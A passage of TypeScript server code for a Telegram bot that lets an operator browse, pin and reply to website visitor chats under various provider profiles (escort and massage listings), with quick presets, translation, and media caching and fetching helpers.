      .replace(/(?:#once|#10s)\b/gi, '')
      .trim();
    if (!cleanedText) return;

    const localizedEdited = await localizeOutboundReplyPayload(mapping.conversationId, {
      text: cleanedText,
    });
    const updated = updateDispatchedTelegramMessageText(
      mapping.conversationId,
      mapping.sentMessageId,
      localizedEdited.text || cleanedText,
      {
        originalText: localizedEdited.originalText,
        translatedTextEn: localizedEdited.translatedTextEn,
        detectedLanguage: localizedEdited.detectedLanguage,
        detectedLanguageName: localizedEdited.detectedLanguageName,
        translatedLang: localizedEdited.translatedLang,
        translatedLangName: localizedEdited.translatedLangName,
      }
    );
    if (updated) {
      await sendTelegramText(
        chatIdStr,
        `✏️ <b>Updated message</b> for <b>${escapeHtml(mapping.visitorLabel)}</b>${formatTranslationConfirmNote(localizedEdited)}`,
        { replyToMessageId: edited.message_id }
      );
    }
    return;
  }

  if (update.callback_query) {
    const cq = update.callback_query;
    const chatIdStr = cq.message?.chat ? String(cq.message.chat.id) : '';
    const data = String(cq.data || '').trim();

    if (!telegramConfig.adminChatId || chatIdStr !== telegramConfig.adminChatId || !telegramConfig.enabled) {
      await answerTelegramCallbackQuery(cq.id, '⚠️ Bridge disabled or unauthorized chat.');
      return;
    }

    if (data === 'qa:unsend') {
      const mapping = cq.message?.message_id
        ? state.telegramMessageMap?.[String(cq.message.message_id)]
        : undefined;
      if (!mapping?.sentMessageId) {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Cannot locate that sent message anymore.');
        return;
      }
      const deleted = deleteDispatchedTelegramMessage(mapping.conversationId, mapping.sentMessageId);
      if (deleted) {
        await Promise.all([
          answerTelegramCallbackQuery(cq.id, '🗑️ Unsent from visitor chat'),
          cq.message?.message_id
            ? editTelegramMessageText(
                chatIdStr,
                cq.message.message_id,
                `🗑️ <i>Unsent message from <b>${escapeHtml(mapping.visitorLabel)}</b> (${escapeHtml(
                  mapping.providerName
                )})</i>`
              )
            : Promise.resolve(),
        ]);
      } else {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Message was already removed.');
      }
      return;
    }

    if (data.startsWith('qr:')) {
      const presetId = data.slice(3);
      const preset = getActiveQuickPresets().find((p) => p.id === presetId);
      if (!preset) {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Preset no longer exists.');
        return;
      }
      const target =
        resolveThreadFromRepliedMessage(cq.message) ||
        (state.pinnedTelegramThread ? { ...state.pinnedTelegramThread, createdAt: Date.now() } : null) ||
        (state.lastForwardedTelegramThread
          ? { ...state.lastForwardedTelegramThread, createdAt: Date.now() }
          : null) ||
        getRecentActiveThreads()[0] ||
        null;
      if (!target) {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Could not locate visitor thread. Tap All Threads.');
        return;
      }

      // Dismiss Telegram button spinner immediately before translation/confirmation roundtrips
      const ackPromise = answerTelegramCallbackQuery(
        cq.id,
        `⚡ Sent "${preset.label}" → ${target.visitorLabel}`
      );
      const rawPayload = renderTelegramPresetPayload(preset, target.profileId);
      const payload = await localizeOutboundReplyPayload(target.conversationId, rawPayload);
      const dispatched = dispatchProviderReplyFromTelegram(target, payload);
      const [, confirm] = await Promise.all([
        ackPromise,
        sendTelegramText(
          chatIdStr,
          `⚡ <b>Sent "${escapeHtml(preset.label)}"</b> → <b>${escapeHtml(target.visitorLabel)}</b> as <b>${escapeHtml(target.providerName)}</b>${formatTranslationConfirmNote(payload)}`,
          {
            ...(cq.message?.message_id ? { replyToMessageId: cq.message.message_id } : {}),
            replyMarkup: buildSentConfirmationKeyboard(),
          }
        ),
      ]);
      if (confirm?.message_id) {
        recordTelegramMapping(confirm.message_id, {
          ...target,
          sentMessageId: dispatched.id,
          createdAt: Date.now(),
        });
      }
      return;
    }

    if (data === 'qa:pin') {
      const target =
        resolveThreadFromRepliedMessage(cq.message) ||
        (state.pinnedTelegramThread ? { ...state.pinnedTelegramThread, createdAt: Date.now() } : null) ||
        (state.lastForwardedTelegramThread
          ? { ...state.lastForwardedTelegramThread, createdAt: Date.now() }
          : null) ||
        getRecentActiveThreads()[0] ||
        null;
      if (!target) {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Thread not found on that message.');
        return;
      }
      state.pinnedTelegramThread = target;
      saveState();
      const [, , controlMsg] = await Promise.all([
        answerTelegramCallbackQuery(cq.id, `📌 Pinned ${target.visitorLabel}`),
        sendTelegramText(
          chatIdStr,
          `📌 <b>Pinned:</b> ${escapeHtml(target.visitorLabel)} → <b>${escapeHtml(
            target.providerName
          )}</b>\nBottom quick-reply keyboard updated — or tap a shortcut button below:`,
          { replyMarkup: buildPersistentMenuKeyboard() }
        ),
        sendTelegramText(
          chatIdStr,
          `⚡ <b>Active Shortcut Menu:</b> ${escapeHtml(target.visitorLabel)} → <b>${escapeHtml(
            target.providerName
          )}</b>\n<code>ref:${escapeHtml(target.visitorId)}|${escapeHtml(target.profileId)}</code>`,
          { replyMarkup: buildAlertInlineKeyboard() }
        ),
      ]);
      if (controlMsg?.message_id) {
        recordTelegramMapping(controlMsg.message_id, {
          ...target,
          createdAt: Date.now(),
        });
      }
      return;
    }

    if (data === 'qa:unpin') {
      state.pinnedTelegramThread = null;
      saveState();
      await Promise.all([
        answerTelegramCallbackQuery(cq.id, '🔓 Active thread pin cleared'),
        sendTelegramText(chatIdStr, '📌 Active thread pin cleared.'),
      ]);
      return;
    }

    if (data === 'qa:threads') {
      const active = getRecentActiveThreads();
      state.lastListedTelegramThreads = active;
      saveState();
      if (active.length === 0) {
        await Promise.all([
          answerTelegramCallbackQuery(cq.id, '📭 No active visitor threads.'),
          sendTelegramText(chatIdStr, '📭 No active visitor conversations yet.'),
        ]);
        return;
      }
      const lines = active.map((t, idx) => {
        const conv = state.conversations[t.conversationId];
        const unread = conv?.adminUnreadCount || 0;
        const preview = conv?.lastMessage?.text
          ? ` — "${escapeHtml(conv.lastMessage.text.slice(0, 40))}"`
          : '';
        const isPinned = state.pinnedTelegramThread?.conversationId === t.conversationId;
        return `<b>${idx + 1}.</b> ${isPinned ? '📌 ' : ''}${escapeHtml(t.visitorLabel)} → <b>${escapeHtml(
          t.providerName
        )}</b>${unread > 0 ? ` (${unread} unread)` : ''}${preview}`;
      });
      lines.push('', '👇 <b>Tap a thread below to pin it</b> &amp; load its 1-tap shortcut menu:');
      await Promise.all([
        answerTelegramCallbackQuery(cq.id, `📋 ${active.length} active threads`),
        sendTelegramText(chatIdStr, lines.join('\n'), {
          replyMarkup: buildThreadsInlineKeyboard(active, Boolean(state.pinnedTelegramThread)),
        }),
      ]);
      return;
    }

    if (data.startsWith('qa:pin_idx:')) {
      const idx = Number(data.slice('qa:pin_idx:'.length));
      let listed = state.lastListedTelegramThreads || [];
      if (listed.length === 0) {
        listed = getRecentActiveThreads();
        state.lastListedTelegramThreads = listed;
      }
      const target = listed[idx];
      if (!target) {
        await answerTelegramCallbackQuery(cq.id, '⚠️ Thread expired. Tap All Threads again.');
        return;
      }
      const pinnedTarget: TelegramThreadMapping = { ...target, createdAt: Date.now() };
      state.pinnedTelegramThread = pinnedTarget;
      saveState();
      const [, , controlMsg] = await Promise.all([
        answerTelegramCallbackQuery(cq.id, `📌 Pinned ${pinnedTarget.visitorLabel}`),
        sendTelegramText(
          chatIdStr,
          `📌 <b>Pinned:</b> ${escapeHtml(pinnedTarget.visitorLabel)} → <b>${escapeHtml(
            pinnedTarget.providerName
          )}</b>\nBottom quick-reply keyboard updated — or tap a shortcut button below:`,
          { replyMarkup: buildPersistentMenuKeyboard() }
        ),
        sendTelegramText(
          chatIdStr,
          `⚡ <b>Active Shortcut Menu:</b> ${escapeHtml(pinnedTarget.visitorLabel)} → <b>${escapeHtml(
            pinnedTarget.providerName
          )}</b>\n<code>ref:${escapeHtml(pinnedTarget.visitorId)}|${escapeHtml(pinnedTarget.profileId)}</code>`,
          { replyMarkup: buildAlertInlineKeyboard() }
        ),
      ]);
      if (controlMsg?.message_id) {
        recordTelegramMapping(controlMsg.message_id, pinnedTarget);
      }
      return;
    }

    await answerTelegramCallbackQuery(cq.id);
    return;
  }

  const tgMsg = update.message;
  if (!tgMsg || !tgMsg.chat) return;

  const chatIdStr = String(tgMsg.chat.id);
  const displayName =
    [tgMsg.chat.first_name, tgMsg.chat.last_name].filter(Boolean).join(' ') ||
    tgMsg.chat.title ||
    tgMsg.chat.username ||
    `Chat ${chatIdStr}`;

  const seenChat: DetectedTelegramChat = {
    chatId: chatIdStr,
    title: displayName,
    username: tgMsg.chat.username,
    lastSeenAt: Date.now(),
  };
  detectedChats = [seenChat, ...detectedChats.filter((c) => c.chatId !== chatIdStr)].slice(0, 20);
  state.detectedTelegramChats = detectedChats;
  saveState();

  const text = (tgMsg.text || tgMsg.caption || '').trim();
  const normText = normalizeShortcutLabel(text);

  if (text === '/id' || text.startsWith('/start')) {
    const isAuthorized = telegramConfig.adminChatId && chatIdStr === telegramConfig.adminChatId;
    const statusLine = isAuthorized
      ? '✅ This chat is linked as the Authorized Operator.'
      : telegramConfig.adminChatId
      ? '⚠️ This chat is NOT currently set as the Admin Chat ID.'
      : 'ℹ️ Paste this Chat ID into Admin Console → Security & Cloud → Telegram Bridge (or click Detect ID).';
    await sendTelegramText(
      chatIdStr,
      [
        `🤖 <b>Dispatch Desk Telegram Bridge</b>`,
        `🆔 <b>Your Chat ID:</b> <code>${escapeHtml(chatIdStr)}</code>`,
        statusLine,
        '',
        `<b>Zero-Typing &amp; Reply Controls:</b>`,
        `• Tap the inline quick-reply buttons attached to every visitor alert`,
        `• Tap <b>📌 Pin Thread</b> + use the bottom preset keyboard`,
        `• Or Swipe/Reply with custom text, photos, video, or voice notes`,
      ].join('\n'),
      isAuthorized ? { replyMarkup: buildPersistentMenuKeyboard() } : undefined
    );
    return;
  }

  if (!telegramConfig.adminChatId || chatIdStr !== telegramConfig.adminChatId) {
    return;
  }
  if (!telegramConfig.enabled) return;

  if (text === '/menu') {
    await sendTelegramText(
      chatIdStr,
      state.pinnedTelegramThread
        ? `⌨️ <b>Quick-Reply Menu Loaded</b>\n📌 Currently pinned: <b>${escapeHtml(
            state.pinnedTelegramThread.visitorLabel
          )} → ${escapeHtml(state.pinnedTelegramThread.providerName)}</b>`
        : `⌨️ <b>Quick-Reply Menu Loaded</b>\nTap <b>📋 Threads</b> below or <b>📌 Pin Thread</b> on any visitor alert to send presets in 1 tap.`,
      { replyMarkup: buildPersistentMenuKeyboard() }
    );
    return;
  }

  if (text === '/help') {
    await sendTelegramText(
      chatIdStr,
      [
        `📘 <b>Telegram Dispatch Commands</b>`,
        `• <b>One-Tap Buttons:</b> Tap preset buttons right under any visitor alert to reply with zero typing.`,
        `• <b>Swipe/Reply</b> to any forwarded visitor alert to answer with custom text, photo, video, voice note, or location. Add <code>#once</code> in caption for View-Once 10s.`,
        `• <code>/menu</code> — open the persistent bottom quick-reply keyboard`,
        `• <code>/threads</code> — list active conversations with 1-tap Pin buttons`,
        `• <code>/use &lt;num&gt;</code> — pin a thread for rapid back-and-forth presets &amp; photos`,
        `• <code>/unpin</code> — clear the pinned thread`,
        `• <code>/r &lt;num&gt; [message]</code> — reply (or attach photo with caption) to thread #num`,
      ].join('\n'),
      { replyMarkup: buildPersistentMenuKeyboard() }
    );
    return;
  }

  if (
    text === '/unpin' ||
    text === '/clear' ||
    normText === normalizeShortcutLabel('🔓 Unpin') ||
    normText === 'unpin'
  ) {
    state.pinnedTelegramThread = null;
    saveState();
    await sendTelegramText(chatIdStr, '📌 Active thread pin cleared.');
    return;
  }

  if (
    text === '/threads' ||
    normText === normalizeShortcutLabel('📋 Threads') ||
    normText === normalizeShortcutLabel('📋 All Threads')
  ) {
    const active = getRecentActiveThreads();
    if (active.length === 0) {
      await sendTelegramText(chatIdStr, '📭 No active visitor conversations yet.');
      return;
    }

    state.lastListedTelegramThreads = active;
    saveState();
    const lines = active.map((t, idx) => {
      const conv = state.conversations[t.conversationId];
      const unread = conv?.adminUnreadCount || 0;
      const preview = conv?.lastMessage?.text
        ? ` — "${escapeHtml(conv.lastMessage.text.slice(0, 42))}"`
        : '';
      const isPinned = state.pinnedTelegramThread?.conversationId === t.conversationId;
      return `<b>${idx + 1}.</b> ${isPinned ? '📌 ' : ''}${escapeHtml(t.visitorLabel)} → <b>${escapeHtml(
        t.providerName
      )}</b>${unread > 0 ? ` (${unread} unread)` : ''}${preview}`;
    });
    lines.push(
      '',
      '👇 Tap a thread below to pin it &amp; load its zero-typing shortcut menu:'
    );
    await sendTelegramText(chatIdStr, lines.join('\n'), {
      replyMarkup: buildThreadsInlineKeyboard(active, Boolean(state.pinnedTelegramThread)),
    });
    return;
  }

  const useCmdMatch = /^\/use\s+(\d+)$/i.exec(text);
  if (useCmdMatch) {
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(useCmdMatch[1]) - 1;
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(chatIdStr, '⚠️ Thread number not found. Send <code>/threads</code> first.');
      return;
    }
    const pinnedTarget: TelegramThreadMapping = { ...target, createdAt: Date.now() };
    state.pinnedTelegramThread = pinnedTarget;
    saveState();
    const [, controlMsg] = await Promise.all([
      sendTelegramText(
        chatIdStr,
        `📌 Pinned: <b>${escapeHtml(pinnedTarget.visitorLabel)} → ${escapeHtml(
          pinnedTarget.providerName
        )}</b>\nTap any preset button below or send photos/text to deliver straight to this thread.`,
        { replyMarkup: buildPersistentMenuKeyboard() }
      ),
      sendTelegramText(
        chatIdStr,
        `⚡ <b>Active Shortcut Menu:</b> ${escapeHtml(pinnedTarget.visitorLabel)} → <b>${escapeHtml(
          pinnedTarget.providerName
        )}</b>\n<code>ref:${escapeHtml(pinnedTarget.visitorId)}|${escapeHtml(pinnedTarget.profileId)}</code>`,
        { replyMarkup: buildAlertInlineKeyboard() }
      ),
    ]);
    if (controlMsg?.message_id) {
      recordTelegramMapping(controlMsg.message_id, pinnedTarget);
    }
    return;
  }

  const sendPendingMatch = /^\/send\s+(\d+)$/i.exec(text);
  if (sendPendingMatch) {
    const pending = state.pendingTelegramMedia;
    if (!pending || Date.now() - pending.createdAt > 10 * 60 * 1000) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ No recent queued image found. Send or swipe/reply with your photo directly.'
      );
      return;
    }
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(sendPendingMatch[1]) - 1;
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(chatIdStr, '⚠️ Thread number not found. Send <code>/threads</code> first.');
      return;
    }
    const queued = await localizeOutboundReplyPayload(target.conversationId, pending.payload);
    state.pendingTelegramMedia = null;
    dispatchProviderReplyFromTelegram(target, queued);
    return;
  }

  const replyCmdMatch = /^\/(?:r|reply)\s+(\d+)(?:\s+([\s\S]+))?$/i.exec(text);
  if (replyCmdMatch) {
    let listed = state.lastListedTelegramThreads || [];
    if (listed.length === 0) {
      listed = getRecentActiveThreads();
      state.lastListedTelegramThreads = listed;
    }
    const idx = Number(replyCmdMatch[1]) - 1;
    const replyBody = (replyCmdMatch[2] || '').trim();
    const target = listed[idx];
    if (!target) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Thread number not found. Send <code>/threads</code> first to refresh the numbered list.'
      );
      return;
    }
    const rawPayload = extractTelegramMediaPayload(tgMsg, replyBody);
    if (!rawPayload) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Include a message or attach a photo/media with <code>/r 1</code>.'
      );
      return;
    }
    const payload = await localizeOutboundReplyPayload(target.conversationId, rawPayload);
    dispatchProviderReplyFromTelegram(target, payload);
    return;
  }

  const fallbackLatestThread =
    !state.pinnedTelegramThread &&
    state.lastForwardedTelegramThread &&
    Date.now() - (state.lastForwardedTelegramThread.createdAt || 0) < 4 * 60 * 60 * 1000
      ? state.lastForwardedTelegramThread
      : !state.pinnedTelegramThread
      ? getRecentActiveThreads()[0] || null
      : null;

  // 1. Check persistent bottom quick-preset buttons FIRST (even if user has an alert swiped/replied!)
  const matchedPreset =
    normText && !text.startsWith('/')
      ? getActiveQuickPresets().find((p) => normalizeShortcutLabel(p.label) === normText)
      : undefined;
  if (matchedPreset) {
    const repliedTarget = tgMsg.reply_to_message?.message_id
      ? resolveThreadFromRepliedMessage(tgMsg.reply_to_message)
      : null;
    const targetThread = repliedTarget || state.pinnedTelegramThread || fallbackLatestThread;
    if (!targetThread) {
      const active = getRecentActiveThreads();
      state.lastListedTelegramThreads = active;
      saveState();
      await sendTelegramText(
        chatIdStr,
        active.length > 0
          ? `⚠️ Pin a thread first, or tap <b>📌 Pin Thread</b> on any visitor alert.\n\n👇 Tap a recent thread to pin it:`
          : '📭 No active visitor threads yet.',
        active.length > 0
          ? { replyMarkup: buildThreadsInlineKeyboard(active, Boolean(state.pinnedTelegramThread)) }
          : undefined
      );
      return;
    }
    const rawPayload = renderTelegramPresetPayload(matchedPreset, targetThread.profileId);
    const payload = await localizeOutboundReplyPayload(targetThread.conversationId, rawPayload);
    dispatchProviderReplyFromTelegram(targetThread, payload);
    return;
  }

  // 2. Swipe/Reply to a forwarded visitor message (or previous confirmation)
  const replyToId = tgMsg.reply_to_message?.message_id;
  if (replyToId) {
    const mapping = resolveThreadFromRepliedMessage(tgMsg.reply_to_message);
    if (!mapping) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Could not match that replied message to a visitor thread. Use <code>/threads</code> and <code>/r 1 Your message</code>.'
      );
      return;
    }

    const rawPayload = extractTelegramMediaPayload(tgMsg);
    if (!rawPayload) {
      await sendTelegramText(
        chatIdStr,
        '⚠️ Unsupported reply type. Send text, photo, video, voice note, or location.'
      );
      return;
    }

    const payload = await localizeOutboundReplyPayload(mapping.conversationId, rawPayload);
    dispatchProviderReplyFromTelegram(mapping, payload);
    return;
  }

  // 3. Direct reply to pinned/latest-active thread
  const directTarget = state.pinnedTelegramThread || fallbackLatestThread;
  if (directTarget && !text.startsWith('/')) {
    const rawPayload = extractTelegramMediaPayload(tgMsg);
    if (rawPayload) {
      const payload = await localizeOutboundReplyPayload(directTarget.conversationId, rawPayload);
      dispatchProviderReplyFromTelegram(directTarget, payload);
      return;
    }
  }

  const mediaPayload = extractTelegramMediaPayload(tgMsg);
  if (mediaPayload && (mediaPayload.imageUrl || mediaPayload.videoUrl || mediaPayload.audioUrl)) {
    const active = getRecentActiveThreads();
    state.lastListedTelegramThreads = active;
    if (active.length === 0) {
      saveState();
      await sendTelegramText(chatIdStr, '📭 No active visitor threads yet to receive this media.');
      return;
    }
    state.pendingTelegramMedia = { payload: mediaPayload, createdAt: Date.now() };
    saveState();
    const lines = [
      `📸 <b>Media cached & ready!</b> Choose which visitor to send it to:`,
      ...active.map(
        (t, idx) =>
          `<b>${idx + 1}.</b> ${escapeHtml(t.visitorLabel)} → <b>${escapeHtml(
            t.providerName
          )}</b> — send <code>/send ${idx + 1}</code>`
      ),
      '',
      `💡 Tip: Swipe/reply directly on any visitor alert, or tap <b>📌 Pin Thread</b>.`,
    ];
    await sendTelegramText(chatIdStr, lines.join('\n'), { replyToMessageId: tgMsg.message_id });
    return;
  }

  if (text && !text.startsWith('/')) {
    await sendTelegramText(
      chatIdStr,
      '📭 No active visitor threads yet. Once a visitor sends a message on the site, reply here or tap quick-reply buttons.',
      { replyMarkup: buildPersistentMenuKeyboard() }
    );
  }
}

const MEDIA_CACHE_DIR = path.resolve(DATA_DIR, 'media-cache');
interface CachedMediaEntry {
  buf: Buffer;
  contentType: string;
}
const telegramMediaCache = new Map<string, CachedMediaEntry>();
const telegramFileIdCache = new Map<string, string>();

function ensureDataDir() {
  try {
    if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
    if (!fs.existsSync(MEDIA_CACHE_DIR)) fs.mkdirSync(MEDIA_CACHE_DIR, { recursive: true });
  } catch {
    // ignore
  }
}

function setRamMediaCache(key: string, entry: CachedMediaEntry) {
  if (telegramMediaCache.size > 80) {
    const firstKey = telegramMediaCache.keys().next().value;
    if (firstKey) telegramMediaCache.delete(firstKey);
  }
  telegramMediaCache.set(key, entry);
}

function getSafeMediaCacheKey(rawId: string): string {
  return String(rawId || '').replace(/[^a-zA-Z0-9_\-]/g, '_').slice(0, 120);
}

const KNOWN_PROFILE_ID_TO_IMAGE: Record<string, string> = {
  'female-escort-1': '/assets/images/ext_sophia_1.webp',
  'female-escort-2': '/assets/images/ext_victoria_1.webp',
  'female-escort-3': '/assets/images/ext_natalia_1.webp',
  'female-escort-4': '/src/assets/images/aria_1.webp',
  'female-escort-5': '/src/assets/images/scarlett_1.jpg',
  'female-escort-6': '/src/assets/images/nadia_1.webp',
  'female-escort-7': '/src/assets/images/gabriella_1.webp',
  'derek-muscular': '/src/assets/images/portrait_alei_main.jpg',
  'jean-paul': '/src/assets/images/portrait_jean_paul_main.jpg',
  'brock-huge': '/src/assets/images/portrait_huge_guy_1791694840776.jpg',
  mateo: '/src/assets/images/mateo_main.jpg',
  julian: '/src/assets/images/daddy4you_main.jpg',
  manny: '/src/assets/images/portrait_manny_main.jpg',
  'lucas-simp': '/src/assets/images/portrait_lucas_main.jpg',
  nyjah: '/src/assets/images/portrait_nyjah_main.jpg',
  thomas: '/src/assets/images/portrait_thomas_main.jpg',
  shota: '/src/assets/images/portrait_shota_main.jpg',
  'valentina-trans': '/assets/images/ext_valentina_1.webp',
  'chloe-trans': '/src/assets/images/portrait_trans_chloe_1.webp',
  'sasha-trans': '/src/assets/images/portrait_trans_sasha_1.jpg',
  'isabella-trans': '/src/assets/images/portrait_trans_isabella_1.webp',
  'maya-trans': '/src/assets/images/portrait_trans_maya_1.jpg',
  'nikki-trans': '/src/assets/images/portrait_trans_nikki_1.webp',
  'elena-trans': '/src/assets/images/portrait_trans_elena_1.webp',
  'massage-new-1': '/src/assets/images/isabella_1.jpg',
  'massage-new-2': '/assets/images/ext_lily_1.webp',
  'massage-new-3': '/src/assets/images/camila_1.webp',
  'massage-new-8': '/src/assets/images/elena_star_1.jpg',
  'massage-new-9': '/assets/images/ext_luna_1.webp',
};

let distAssetIndexCache: Map<string, string> | null = null;

function resolvePublicAssetUrl(rawUrl: string): string {
  const trimmed = String(rawUrl || '').trim();
  if (!trimmed || !trimmed.startsWith('/src/assets/')) return trimmed;

  try {
    if (!distAssetIndexCache) {
      const nextMap = new Map<string, string>();
      const distAssetsDir = path.resolve(process.cwd(), 'dist', 'assets');
      if (fs.existsSync(distAssetsDir)) {
        for (const file of fs.readdirSync(distAssetsDir)) {
          const ext = path.extname(file);
          const base = path.basename(file, ext);
          const unhashed = base.replace(/-[A-Za-z0-9_-]{6,12}$/, '') + ext;
          if (!nextMap.has(unhashed)) {
            nextMap.set(unhashed, `/assets/${file}`);
          }
          if (!nextMap.has(file)) {
            nextMap.set(file, `/assets/${file}`);
          }
        }
      }
      distAssetIndexCache = nextMap;
    }
    const cleanFile = path.basename(trimmed.split('?')[0].split('#')[0]);
    return distAssetIndexCache.get(cleanFile) || trimmed;
  } catch {
    return trimmed;
  }
}

function getProviderImageCandidates(profileId: string, fallbackImage?: string): string[] {
  const match = state.profiles.find((p) => String(p.id || '') === profileId);
  const rawList: string[] = [];
  if (match) {
    if (typeof match.image === 'string' && match.image.trim()) {
      rawList.push(resolvePublicAssetUrl(match.image.trim()));
    }
    if (Array.isArray(match.album)) {
      for (const item of match.album) {
        if (typeof item === 'string' && item.trim()) {
          rawList.push(resolvePublicAssetUrl(item.trim()));
        }
      }
    }
  }
  if (fallbackImage && fallbackImage.trim()) {
    rawList.push(resolvePublicAssetUrl(fallbackImage.trim()));
  }
  const knownImage = KNOWN_PROFILE_ID_TO_IMAGE[profileId];
  if (knownImage) {
    rawList.push(resolvePublicAssetUrl(knownImage));
  }
  return Array.from(new Set(rawList));
}

interface ResolvedTelegramPhoto {
  fileId?: string;
  buf?: Buffer;
  mime: string;
  filename: string;
  externalUrl?: string;
}

function detectMimeFromBuffer(buf: Buffer, fallbackMime = 'image/jpeg'): string {
  if (buf.length >= 12) {
    if (buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff) return 'image/jpeg';
    if (buf[0] === 0x89 && buf[1] === 0x50 && buf[2] === 0x4e && buf[3] === 0x47) return 'image/png';
    if (buf.subarray(0, 4).toString('ascii') === 'RIFF' && buf.subarray(8, 12).toString('ascii') === 'WEBP') {
      return 'image/webp';
    }
    if (buf.subarray(0, 3).toString('ascii') === 'GIF') return 'image/gif';
  }
  return fallbackMime;
}

async function ensureTelegramCompatiblePhotoBuffer(
  rawBuf: Buffer,
  rawMime: string,
  _cacheSeed: string
): Promise<{ buf: Buffer; mime: string; filename: string } | null> {
  if (!rawBuf || rawBuf.length < 100) return null;
  const detectedMime = detectMimeFromBuffer(rawBuf, rawMime);
  const ext = detectedMime === 'image/png' ? 'png' : 'jpg';
  return { buf: rawBuf, mime: detectedMime, filename: `photo.${ext}` };
}

function findLocalImagePath(rawUrl: string): string | null {
  const cleanUrl = rawUrl.split('?')[0].split('#')[0];
  const rel = cleanUrl.replace(/^\/+/, '');
  if (!rel || rel.includes('..')) return null;

  const root = process.cwd();
  const directCandidates = [
    path.resolve(root, rel),
    path.resolve(root, 'public', rel),
    path.resolve(root, 'dist', rel),
  ];

  const baseName = path.basename(rel);
  const unhashedBase = baseName.replace(/-[A-Za-z0-9_-]{6,12}(\.[a-zA-Z0-9]+)$/, '$1');
  for (const dir of [path.resolve(root, 'src/assets/images'), path.resolve(root, 'public/assets/images')]) {
    directCandidates.push(path.join(dir, baseName));
    if (unhashedBase !== baseName) {
      directCandidates.push(path.join(dir, unhashedBase));
    }
  }

  for (const candidate of directCandidates) {
    if (!candidate.startsWith(root + path.sep)) continue;
    try {
      if (fs.existsSync(candidate) && fs.statSync(candidate).isFile()) {
        return candidate;
      }
    } catch {
      // continue
    }
  }
  return null;
}

async function fetchAndCacheTelegramFile(
  token: string,
  fileId: string,
  fallbackMime: string
): Promise<CachedMediaEntry | null> {
  const safeKey = getSafeMediaCacheKey(fileId);
  if (!safeKey || !token) return null;
  const ramHit = telegramMediaCache.get(safeKey);
  if (ramHit) return ramHit;

  try {
    const fileRes = await callTelegramApi<{ file_path?: string }>(token, 'getFile', {
      file_id: fileId,
    });
    const filePath = fileRes.result?.file_path;
    if (!fileRes.ok || !isSafeTelegramFilePath(filePath)) return null;
    const dl = await fetch(`https://api.telegram.org/file/bot${token}/${filePath}`, {
      redirect: 'manual',
      signal: AbortSignal.timeout(8000),
    });
    if (!dl.ok) return null;
    const contentLen = Number(dl.headers.get('content-length') || 0);
    if (contentLen > 15 * 1024 * 1024) return null;
    const arrayBuf = await dl.arrayBuffer();
    if (arrayBuf.byteLength > 15 * 1024 * 1024) return null;
    const buf = Buffer.from(arrayBuf);
    const entry = { buf, contentType: fallbackMime };
    setRamMediaCache(safeKey, entry);
    return entry;
  } catch {
    return null;
  }
}

async function fetchRemotePhotoForTelegram(targetUrl: string): Promise<ResolvedTelegramPhoto | null> {
  const safeUrl = await assertSafeExternalUrl(targetUrl);
  if (!safeUrl) return null;

  try {
    const resp = await fetch(safeUrl.toString(), {
      headers: { Accept: 'image/*,*/*;q=0.8' },
      redirect: 'manual',
      signal: AbortSignal.timeout(2200),
    });
    if (resp.ok) {
      const contentLen = Number(resp.headers.get('content-length') || 0);
      if (contentLen <= 10 * 1024 * 1024) {
        const arr = await resp.arrayBuffer();
        if (arr.byteLength <= 10 * 1024 * 1024) {
          const rawBuf = Buffer.from(arr);
          const headerMime = (resp.headers.get('content-type') || '').split(';')[0].trim();
          const detected = detectMimeFromBuffer(rawBuf, headerMime || 'image/jpeg');
          if (rawBuf.length > 100 && (detected === 'image/jpeg' || detected === 'image/png')) {
            const normalized = await ensureTelegramCompatiblePhotoBuffer(rawBuf, detected, safeUrl.toString());
            if (normalized) return { ...normalized };
          }
        }
      }
    }
  } catch {
    // fallback
  }
  return { externalUrl: safeUrl.toString(), mime: 'image/jpeg', filename: 'photo.jpg' };
}

async function resolvePhotoForTelegram(imageUrl: string): Promise<ResolvedTelegramPhoto | null> {
  if (!imageUrl) return null;
  const cachedTgId = telegramFileIdCache.get(imageUrl);
  if (cachedTgId) {
    return { fileId: cachedTgId, mime: 'image/jpeg', filename: 'photo.jpg' };
  }

  if (imageUrl.startsWith('data:')) {
    const match = /^data:([^;]+);base64,(.+)$/.exec(imageUrl);
    if (!match) return null;
    const rawMime = match[1] || 'image/jpeg';
    const rawBuf = Buffer.from(match[2], 'base64');
    const normalized = await ensureTelegramCompatiblePhotoBuffer(rawBuf, rawMime, imageUrl.slice(0, 256));
    return normalized ? { ...normalized } : null;
  }

  if (imageUrl.startsWith('/api/media/telegram/')) {
    const fileIdMatch = /^\/api\/media\/telegram\/([^?]+)/.exec(imageUrl);
    if (fileIdMatch?.[1]) {
      const fileId = decodeURIComponent(fileIdMatch[1]);
      const cached = await fetchAndCacheTelegramFile(telegramConfig.botToken, fileId, 'image/jpeg');
      if (cached) {
        const normalized = await ensureTelegramCompatiblePhotoBuffer(cached.buf, cached.contentType, fileId);
        return normalized ? { ...normalized } : null;
      }
    }
    return null;
  }

  if (/^https?:\/\//i.test(imageUrl)) {
    return fetchRemotePhotoForTelegram(imageUrl);
  }

  const localPath = findLocalImagePath(imageUrl);
  if (localPath) {
    try {
      const rawBuf = fs.readFileSync(localPath);
      const ext = path.extname(localPath).toLowerCase();
      const rawMime = ext === '.png' ? 'image/png' : ext === '.webp' ? 'image/webp' : ext === '.gif' ? 'image/gif' : 'image/jpeg';
      const detected = detectMimeFromBuffer(rawBuf, rawMime);
      if (detected === 'image/jpeg' || detected === 'image/png') {
